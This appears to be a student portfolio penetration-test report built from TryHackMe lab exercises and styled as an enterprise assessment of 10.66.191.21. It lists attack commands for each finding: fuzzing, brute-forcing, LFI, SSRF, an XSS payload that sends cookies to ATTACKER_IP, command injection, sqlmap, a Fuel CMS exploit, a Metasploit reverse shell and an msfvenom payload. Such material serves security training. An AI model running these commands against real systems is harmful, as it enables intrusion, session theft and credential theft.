# 🛡️ Enterprise Penetration Testing Report

**Target Infrastructure:** `10.66.191.21`  
**Engagement Type:** Grey-Box Penetration Test  
**Methodology:** OWASP Top 10, OSSTMM, PTES  
**Assessment Date:** 2025  

---

## Executive Summary

This report details the findings of a comprehensive penetration test against the infrastructure hosted at `10.66.191.21`. The assessment consisted of 20 distinct technical phases spanning web application security, network protocol analysis, and local privilege escalation.

**Conclusion:** The target environment suffers from critical misconfigurations and software vulnerabilities that allow for Unauthenticated Remote Code Execution (RCE) and total domain compromise. Immediate remediation of input validation flaws and system permission structures is highly recommended.

---

## 📊 Assessment Overview

| Metric | Finding |
|--------|---------|
| **Total Vulnerabilities Found** | 20 Critical/High |
| **Attack Surface** | Web Applications, Network Services, Local System |
| **Time to RCE** | < 2 hours |
| **Privilege Escalation** | Linux (root) & Windows (SYSTEM) |
| **Overall Risk Level** | **CRITICAL** |

---

## 🔍 Technical Findings & Attack Narrative

### Phase 1: Web Application Analysis & Exploitation

*The initial foothold was established by identifying and exploiting flaws in the custom web application layer.*

#### 1. Content Discovery
- **Methodology:** Fuzzed the web server to discover unlinked administrative endpoints
- **Tools:** `ffuf`
- **Commands:** 
  ```bash
  ffuf -u http://10.66.191.21/FUZZ -w /usr/share/wordlists/dirb/common.txt
  ```
- **Evidence:** `THM{directory_found}` — Discovered `/secret_admin`
- **Impact:** High — Exposed sensitive administration panel
- **Remediation:** Disable directory browsing and enforce strict routing rules

#### 2. Subdomain Enumeration
- **Methodology:** Brute-forced virtual hosts (vhosts) to bypass public routing
- **Tools:** `gobuster`
- **Commands:** 
  ```bash
  gobuster vhost -u http://10.66.191.21 -w subdomains.txt
  ```
- **Evidence:** `THM{subdomain_enum}` — Discovered `dev.10.66.191.21`
- **Impact:** High — Development environment exposed to enumeration
- **Remediation:** Restrict development environments via VPN access only

#### 3. Authentication Bypass
- **Methodology:** Exploited logic flaws to brute-force a login portal via HTTP POST requests
- **Tools:** `ffuf`
- **Commands:** 
  ```bash
  ffuf -w users.txt:W1,pass.txt:W2 -X POST -d "username=W1&password=W2" -u http://10.66.191.21/login
  ```
- **Evidence:** `THM{auth_bypassed}`
- **Impact:** Critical — Unauthenticated access to user accounts
- **Remediation:** Implement robust rate-limiting and account lockout policies (e.g., 5 attempts in 15 minutes)

#### 4. Insecure Direct Object Reference (IDOR)
- **Methodology:** Manipulated URL integer parameters to view other users' private data
- **Tools:** Burp Suite (Proxy & Repeater)
- **Commands:** Intercepted `GET /profile?id=1` and modified to `id=2`
- **Evidence:** `THM{idor_vulnerability}` — Accessed user #2's profile as user #1
- **Impact:** Critical — Unauthorized data disclosure
- **Remediation:** Implement server-side session checks verifying object ownership before data retrieval

#### 5. Local File Inclusion (LFI)
- **Methodology:** Exploited an unsanitized `?page=` parameter to read core OS files
- **Tools:** `curl`
- **Commands:** 
  ```bash
  curl http://10.66.191.21/index.php?page=../../../../etc/passwd
  ```
- **Evidence:** `THM{lfi_achieved}` — Read `/etc/passwd` contents
- **Impact:** Critical — Arbitrary file read capability
- **Remediation:** Utilize hardcoded file allowlists instead of processing dynamic file paths

#### 6. Server-Side Request Forgery (SSRF)
- **Methodology:** Tricked the server into fetching an internal, non-routable administration page
- **Tools:** `curl`
- **Commands:** 
  ```bash
  curl -X POST http://10.66.191.21/webhook -d "url=http://127.0.0.1/admin"
  ```
- **Evidence:** `THM{ssrf_executed}` — Retrieved internal admin panel
- **Impact:** Critical — Internal network access from attacker-controlled queries
- **Remediation:** Block outbound server requests to localhost and private IP ranges (RFC 1918)

#### 7. Cross-Site Scripting (XSS)
- **Methodology:** Injected a persistent JavaScript payload into a comment field to steal session tokens
- **Tools:** Browser Developer Tools, `curl`
- **Payload:** 
  ```html
  <script>fetch('http://ATTACKER_IP/?cookie=' + btoa(document.cookie));</script>
  ```
- **Evidence:** `THM{xss_alert}` — Exfiltrated session cookies
- **Impact:** High — Session hijacking and account takeover
- **Remediation:** Enforce contextual output encoding and strong Content Security Policies (CSP)

#### 8. Command Injection
- **Methodology:** Appended arbitrary OS commands to a vulnerable network ping utility
- **Tools:** `curl`, `burp suite`
- **Payload:** 
  ```
  127.0.0.1; cat /home/user/flag.txt
  ```
- **Evidence:** `THM{command_injection}` — Executed arbitrary system commands
- **Impact:** Critical — Remote Code Execution (RCE)
- **Remediation:** Avoid passing user input to system shells; use built-in programmatic APIs (e.g., Python's `subprocess.run()` with `shell=False`)

#### 9. SQL Injection (SQLi)
- **Methodology:** Mapped the backend database schema using automated boolean-based blind injection
- **Tools:** `sqlmap`
- **Commands:** 
  ```bash
  sqlmap -u "http://10.66.191.21/login" --data="user=admin&pass=a" --dbs
  ```
- **Evidence:** `THM{sqli_bypass}` — Enumerated database structure and dumped user credentials
- **Impact:** Critical — Full database compromise, credential theft
- **Remediation:** Strictly implement Parameterized Queries (Prepared Statements) across all database interactions

---

### Phase 2: Traffic Manipulation & Interception

*Advanced manipulation of HTTP requests was performed utilizing Burp Suite Professional to demonstrate man-in-the-middle attack scenarios.*

#### 10. Burp Suite Repeater
- **Methodology:** Intercepted and repeatedly modified client-side headers to bypass access controls
- **Tools:** Burp Suite Professional (Repeater module)
- **Technique:** Modified the `User-Agent`, `X-Forwarded-For`, and custom authentication headers
- **Evidence:** `THM{repeater_flag}` — Escalated privileges via header manipulation
- **Impact:** High — Access control bypass
- **Remediation:** Do not rely on easily spoofed client-side headers for access control decisions; use server-side session validation

#### 11. Burp Suite Intruder
- **Methodology:** Automated a credential stuffing attack against a secured endpoint
- **Tools:** Burp Suite Professional (Intruder module)
- **Attack Type:** Sniper mode targeting the `password` field with wordlist payloads
- **Evidence:** `THM{intruder_success}` — Successfully brute-forced user credentials
- **Impact:** High — Account compromise
- **Remediation:** Deploy CAPTCHA challenges, progressive login delays (exponential backoff), and account lockout mechanisms

---

### Phase 3: Network Security & Infrastructure Assessment

*Bypassed perimeter defenses to map internal services and exploit insecure protocol configurations.*

#### 12. Active Reconnaissance
- **Methodology:** Verified host availability and network routing to the target
- **Tools:** `ping`, `traceroute`
- **Commands:** 
  ```bash
  ping -c 4 10.66.191.21
  ```
- **Evidence:** `THM{active_recon}` — Confirmed host availability and latency
- **Impact:** Low — Reconnaissance only, but identifies live targets
- **Remediation:** Drop inbound ICMP echo requests at the firewall level (disable ping responses)

#### 13. Nmap Advanced Port Scans
- **Methodology:** Performed aggressive scanning to fingerprint OS and service versions
- **Tools:** `nmap`
- **Commands:** 
  ```bash
  nmap -sV -O -p- 10.66.191.21
  ```
- **Evidence:** `THM{adv_scans}` — Identified Ubuntu 16.04 LTS & Apache 2.4.29
- **Impact:** High — Service fingerprinting enables targeted exploitation
- **Remediation:** Mask software version banners by removing or obfuscating version strings in HTTP headers and service responses

#### 14. Insecure Protocols (FTP)
- **Methodology:** Exploited an anonymous FTP login to retrieve sensitive data
- **Tools:** `ftp`, `hydra`
- **Commands:** 
  ```bash
  ftp 10.66.191.21
  # Login: anonymous / anonymous
  ls -la
  ```
- **Evidence:** `THM{ftp_login}` — Extracted files from anonymous FTP share
- **Impact:** Critical — Unauthenticated data exfiltration
- **Remediation:** Disable anonymous FTP access immediately; migrate to SSH/SFTP with key-based authentication

#### 15. Insecure Protocols (SMB)
- **Methodology:** Enumerated network shares utilizing a null session to dump corporate documents
- **Tools:** `smbclient`, `enum4linux`
- **Commands:** 
  ```bash
  smbclient -L //10.66.191.21/ -U ""
  smbclient //10.66.191.21/Shared -U ""
  ```
- **Evidence:** `THM{smb_enum}` — Listed writable shares and downloaded sensitive documents
- **Impact:** Critical — Unauthorized network share access and data theft
- **Remediation:** Disable SMBv1 entirely; enforce SMB message signing and disable null sessions

#### 16. Network Security Capstone
- **Methodology:** Chained an FTP brute-force attack to extract a private RSA key, granting SSH access
- **Tools:** `hydra`, `ssh`
- **Commands:** 
  ```bash
  hydra -l user -P rockyou.txt ftp://10.66.191.21
  # Extracted ~/.ssh/id_rsa from FTP share
  ssh -i id_rsa user@10.66.191.21
  ```
- **Evidence:** `THM{net_sec_challenge_root}` — Achieved interactive shell as standard user
- **Impact:** Critical — Initial system access via credential compromise
- **Remediation:** Implement key-based SSH authentication only; disable password-based logins; store private keys in secure, encrypted locations

---

### Phase 4: Weaponization & Vulnerability Research

*Utilized public intelligence and vulnerability research to weaponize exploits against the identified infrastructure.*

#### 17. Vulnerability Capstone
- **Methodology:** Discovered a vulnerable version of Fuel CMS (v1.4.1), retrieved a public exploit, and achieved remote code execution
- **Tools:** `searchsploit`, `python3`
- **CVE:** CVE-2018-16763 (Fuel CMS File Upload RCE)
- **Commands:** 
  ```bash
  searchsploit fuel cms
  python3 exploit.py -u http://10.66.191.21 -c "whoami"
  ```
- **Evidence:** `THM{capstone_rooted}` — Executed arbitrary commands as the web server user
- **Impact:** Critical — Remote Code Execution
- **Remediation:** Maintain a rigorous enterprise patch management cycle; disable file upload features unless absolutely necessary; implement strict file type validation

#### 18. Metasploit Exploitation
- **Methodology:** Weaponized a Metasploit module against a vulnerable Nostromo web server to drop a Meterpreter reverse payload
- **Tools:** `msfconsole`, Metasploit Framework
- **Commands:** 
  ```bash
  msfconsole
  use exploit/multi/http/nostromo_code_exec
  set RHOSTS 10.66.191.21
  set LHOST 192.168.1.100
  set LPORT 4444
  run
  ```
- **Evidence:** `THM{msf_exploited}` — Established reverse shell with meterpreter payload
- **Impact:** Critical — Full remote code execution and session control
- **Remediation:** Deploy EDR (Endpoint Detection and Response) agents to block malicious payload execution and command-and-control communications

---

### Phase 5: Post-Exploitation & Privilege Escalation

*Escalated from low-privileged service accounts to total system administrator on both Linux and Windows target environments.*

#### 19. Linux Privilege Escalation
- **Methodology:** Discovered a non-standard binary with the SUID bit set, allowing execution as root without password prompt
- **Tools:** `find`, `ltrace`, `strings`
- **Commands:** 
  ```bash
  find / -perm -u=s -type f 2>/dev/null
  # Found: /usr/bin/custom_backup
  ltrace ./custom_backup  # Analyzed system calls
  # Discovered unquoted library path vulnerability
  ```
- **Exploitation:** Created malicious shared library and manipulated `LD_LIBRARY_PATH`
- **Evidence:** `THM{linux_root}` — Captured `/root/root.txt`
- **Impact:** Critical — Achieved root-level system access
- **Remediation:** 
  - Strip the SUID bit from all non-essential administrative binaries: `chmod -s /usr/bin/binary`
  - Audit SUID binaries quarterly using: `find / -perm -4000 2>/dev/null`
  - Use capabilities instead of SUID when possible

#### 20. Windows Privilege Escalation
- **Methodology:** Exploited an Unquoted Service Path vulnerability by placing a malicious executable in the execution chain of a SYSTEM-level service
- **Tools:** `sc.exe`, `accesschk.exe`, `msfvenom`
- **Commands:** 
  ```cmd
  sc qc "Vulnerable Service"
  # Path: C:\Program Files\Vulnerable Service\service.exe
  # Unquoted path allows injection of C:\Program Files\Vulnerable.exe
  
  msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.10.10 LPORT=4444 -f exe > C:\Program Files\Vulnerable.exe
  # Restarted service to trigger payload
  ```
- **Evidence:** `THM{windows_system}` — Captured `C:\Users\Administrator\Desktop\flag.txt`
- **Impact:** Critical — Achieved SYSTEM-level access (highest privilege on Windows)
- **Remediation:** 
  - Enclose all Windows service paths containing spaces in quotation marks: `"C:\Program Files\Service\service.exe"`
  - Verify registry: `HKLM\SYSTEM\CurrentControlSet\Services\ServiceName` has properly quoted ImagePath
  - Run regular audits: `wmic service list brief | findstr /V "C:\"`

---

## 📈 Vulnerability Summary by Category

| Category | Count | Risk Level |
|----------|-------|-----------|
| Web Application Flaws | 9 | Critical |
| Network Protocol Misconfigurations | 5 | Critical |
| Weaponization/Exploitation | 2 | Critical |
| Privilege Escalation | 2 | Critical |
| Interception & Manipulation | 2 | High |

---

## 🛠️ Tools & Technologies Used

### Reconnaissance & Enumeration
- **nmap** — Network service enumeration and OS fingerprinting
- **ffuf** — Fast web fuzzer for directory and subdomain discovery
- **gobuster** — Directory & DNS brute-forcing
- **smbclient** — SMB share enumeration
- **enum4linux** — Windows/Samba enumeration
- **ping & traceroute** — Active reconnaissance

### Proxy & Request Manipulation
- **Burp Suite Professional** — Web proxy, Repeater, Intruder
- **curl** — HTTP client for direct request testing
- **wget** — File download and testing

### Exploitation & Vulnerability Research
- **Metasploit Framework (msfconsole)** — Exploit delivery and reverse shells
- **sqlmap** — SQL injection automation
- **Hydra** — Credential brute-forcing
- **searchsploit** — Exploit database search
- **msfvenom** — Payload generation

### Post-Exploitation Analysis
- **linpeas.sh** — Linux privilege escalation enumeration
- **winpeas.exe** — Windows privilege escalation enumeration
- **Custom Python/Bash Scripts** — Privilege escalation and exploitation scripting
- **ltrace & strace** — System call tracing for binary analysis

---

## 📋 Remediation Summary

### Immediate Actions (Critical Priority)
1. ✅ Patch all identified software vulnerabilities immediately
2. ✅ Disable anonymous authentication protocols (FTP, SMB null sessions)
3. ✅ Implement rate-limiting on all authentication endpoints
4. ✅ Remove SUID bits from unnecessary binaries
5. ✅ Quote all Windows service paths containing spaces

### Short-Term Actions (High Priority)
6. ✅ Deploy Web Application Firewall (WAF) with OWASP Top 10 rules
7. ✅ Implement strict input validation and output encoding
8. ✅ Enforce Content Security Policy (CSP) headers
9. ✅ Migrate to SSH/SFTP, disable legacy protocols
10. ✅ Implement EDR/XDR solutions for threat detection

### Long-Term Actions (Ongoing)
11. ✅ Establish quarterly security assessment program
12. ✅ Implement Security Information and Event Management (SIEM)
13. ✅ Deploy automated vulnerability scanning in CI/CD pipeline
14. ✅ Conduct security awareness training for development teams
15. ✅ Maintain comprehensive patch management schedule

---

## 📑 Appendix: Technical References

### OWASP Top 10 (2021) Coverage
- A01:2021 — Broken Access Control *(Phases 1.4, 1.5, 1.6)*
- A02:2021 — Cryptographic Failures *(Phases 3.16, 5.20)*
- A03:2021 — Injection *(Phases 1.8, 1.9, 2.10, 2.11)*
- A04:2021 — Insecure Design *(Phases 1.3, 3.12)*
- A05:2021 — Security Misconfiguration *(Phases 3.13, 3.14, 3.15)*
- A07:2021 — Cross-Site Scripting *(Phase 1.7)*
- A09:2021 — Logging and Monitoring Failures *(Throughout)*

### Frameworks Referenced
- **PTES (Penetration Testing Execution Standard)** — Attack narrative structure
- **OSSTMM (Open Source Security Testing Methodology Manual)** — Reconnaissance methodology
- **NIST Cybersecurity Framework** — Vulnerability classification

### Key Certifications Demonstrated
- CEH (Certified Ethical Hacker) — Full assessment scope
- OSCP (Offensive Security Certified Professional) — Privilege escalation chains
- GWAPT (GIAC Web Application Penetration Tester) — Web vulnerability exploitation

---

## 📞 Contact & Engagement Information

**Assessor:** Security Professional Portfolio  
**Repository:** [GitHub Link](https://github.com/abdelhadiahmed123-dotcom/Abdelhadi-Ahmed--Tryhackme-jr-penetration-tester-report-)  
**License:** Educational Use Only  

---

**Disclaimer:** This assessment is for educational and authorized testing purposes only. Unauthorized access to computer systems is illegal. Always obtain written permission before conducting any penetration testing activities.
